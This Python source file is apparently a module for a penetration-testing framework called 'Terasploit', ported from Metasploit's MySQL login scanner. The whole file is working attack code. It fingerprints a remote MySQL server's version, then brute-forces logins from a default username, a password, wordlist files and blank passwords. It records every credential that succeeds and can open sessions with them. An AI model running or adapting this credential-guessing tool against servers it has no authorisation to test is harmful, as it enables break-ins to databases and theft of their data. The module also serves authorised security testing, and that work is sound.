import socket
from collections.abc import Sequence

from extension.exploit.remote.mysql import (
    AccessDeniedError,
    HostNotPrivileged,
    MySQLClient,
    MySQLClientError,
    PacketIO,
)
from terasploit.module.auxiliary import Auxiliary
from terasploit.module.intel import HostRecord, ServiceRecord


class TerasploitModule(Auxiliary):
    """Login MySQL credentials against remote servers."""

    NAME: str = "MySQL Login Utility"
    DESCRIPTION: str = "MySQL server login utility."
    AUTHOR: Sequence = [
        "Bernardo Damele A. G. <bernardo.damele[at]gmail.com>",
        "4steroth - Terasploit module",
    ]
    LICENSE: str = "BSD-3-CLAUSE"
    VERSION: str = "1.0"
    RANK: str = "normal"
    REFERENCES: Sequence = [
        ["MSF", "modules/auxiliary/scanner/mysql/mysql_login.rb"],
        ["CVE", "1999-0502"],  # Weak passwords
    ]
    AUXILIARY_MODE: Sequence = [(0, "Login MySQL credentials")]
    OPTIONS: Sequence = ["RHOST", ("RPORT", {"default": 3306}), ("TIMEOUT", {"default": 30})]

    def __init__(self):
        """Initialize MySQL login options."""
        self.register_options(
            [
                self.opt("USERNAME", "root", False, "The username to authenticate as", self.otype.STRING),
                self.opt("PASSWORD", "", False, "The password to authenticate with", self.otype.STRING),
                self.opt("USER_FILE", "", False, "File containing usernames to test", self.otype.PATH),
                self.opt("PASS_FILE", "", False, "File containing passwords to test", self.otype.PATH),
                self.opt("BLANK_PASSWORDS", False, True, "Try blank passwords for all users", self.otype.BOOL),
                self.opt("STOP_ON_SUCCESS", False, True, "Stop testing credentials after the first successful login", self.otype.BOOL),
            ]
        )
        self.register_advanced_options(
            [
                self.opt("CreateSession", True, True, "Create a MySQL session for every successful login", self.otype.BOOL),
            ]
        )

    def check_version(self, host, port, timeout):
        """Check the MySQL server version without authenticating."""
        with socket.create_connection((host, port), timeout=timeout) as connection:
            connection.settimeout(timeout)
            client = MySQLClient(PacketIO(connection))
            handshake = client.parse_server_handshake(client.io.read_packet())

        version = handshake["server_version"]
        return version, self.int_version(version) >= self.int_version("4.1.1")

    def int_version(self, version):
        """Convert a MySQL version into a comparable integer."""
        try:
            parts = version.split("-", 1)[0].split(".")
            numbers = [int(part) for part in parts[:3]]
            if len(numbers) < 2 or any(not 0 <= number <= 255 for number in numbers):
                return 0

            numbers.extend([0] * (3 - len(numbers)))
            return (numbers[0] << 16) | (numbers[1] << 8) | numbers[2]
        except ValueError, AttributeError:
            return 0

    def read_wordlist(self, path):
        """Read nonempty entries from a credential wordlist."""
        if not path:
            return []

        with open(path, encoding="utf-8") as wordlist:
            return [line.strip() for line in wordlist if line.strip()]

    def get_credentials(self, ctx):
        """Generate username and password combinations."""
        usernames = self.read_wordlist(ctx.get_option("USER_FILE"))
        passwords = self.read_wordlist(ctx.get_option("PASS_FILE"))

        username = ctx.get_option("USERNAME") or ""
        password = ctx.get_option("PASSWORD") or ""
        if not usernames:
            usernames = [username]
        else:
            usernames.insert(0, username)
        if not passwords:
            passwords = [password]
        else:
            passwords.insert(0, password)
        if ctx.get_option("BLANK_PASSWORDS"):
            passwords.insert(0, "")

        usernames = list(dict.fromkeys(usernames))
        passwords = list(dict.fromkeys(passwords))

        return [(user, secret) for user in usernames for secret in passwords]

    def attempt_login(self, host, port, timeout, username, password):
        """Attempt authentication using the shared MySQL client."""
        return MySQLClient.connect(
            host,
            username,
            password,
            None,
            port=port,
            timeout=timeout,
        )

    def run(self, ctx):
        """Scan a MySQL server for valid credentials."""
        host = ctx.get_option("RHOST")
        port = ctx.get_option("RPORT")

        timeout = ctx.get_option("TIMEOUT")
        authority = f"{host}:{port}"
        try:
            version, supported = self.check_version(host, port, timeout)
        except (OSError, MySQLClientError, ValueError) as exc:
            ctx.error(f"{authority} - Version check failed: {exc}")
            return
        if not supported:
            ctx.warning(f"{authority} - Unsupported MySQL version: {version}")
            return

        self.record_host(
            ctx,
            HostRecord(
                address=host,
                hostname=None,
                services=[
                    ServiceRecord(
                        port=port,
                        protocol="tcp",
                        name="mysql",
                        product="MySQL",
                        version=version,
                    ),
                ],
            ),
        )

        display_version = version.split("-", 1)[0]
        ctx.success(f"{authority} - Found remote MySQL version {display_version}")
        try:
            credentials = self.get_credentials(ctx)
        except OSError as exc:
            ctx.error(f"Unable to read credential wordlist: {exc}")
            return

        self.bruteforce_creds(ctx, credentials)

    def bruteforce_creds(self, ctx, credentials):
        """Attempt to login mysql credentials."""
        host = ctx.get_option("RHOST")
        port = ctx.get_option("RPORT")

        timeout = ctx.get_option("TIMEOUT")
        authority = f"{host}:{port}"

        successful = 0
        attempts = 0
        for username, password in credentials:
            attempts += 1
            client = None
            try:
                client = self.attempt_login(
                    host,
                    port,
                    timeout,
                    username,
                    password,
                )
            except AccessDeniedError as exc:
                ctx.warning(f"{authority} - {exc}")
                continue
            except HostNotPrivileged as exc:
                ctx.warning(f"{authority} - {exc}")
                continue
            except (OSError, MySQLClientError, TimeoutError) as exc:
                ctx.warning(f"{authority} - {username}: {exc}")
                continue

            successful += 1
            ctx.record_credential(host, username, password)
            ctx.success(f"{authority} - Success: '{username}:{password}'")
            if ctx.get_option("CreateSession"):
                try:
                    ctx.register_mysql_session(
                        client=client,
                        username=username,
                        module=self,
                    )
                    client = None
                except Exception:
                    client.close()
                    raise
            if client is not None:
                client.close()
            if ctx.get_option("STOP_ON_SUCCESS"):
                break

        ctx.info(f"{authority} - Scanned 1 of 1 host(s) (100% complete)")
        ctx.info(
            f"{authority} - Bruteforce completed, "
            f"{'1 credential was successful.' if successful == 1 else f'{successful} credentials were successful.'}"
        )
        if successful and not ctx.get_option("CreateSession"):
            ctx.info(f"{authority} - You can open an MySQL session with these credentials and CreateSession set to true")
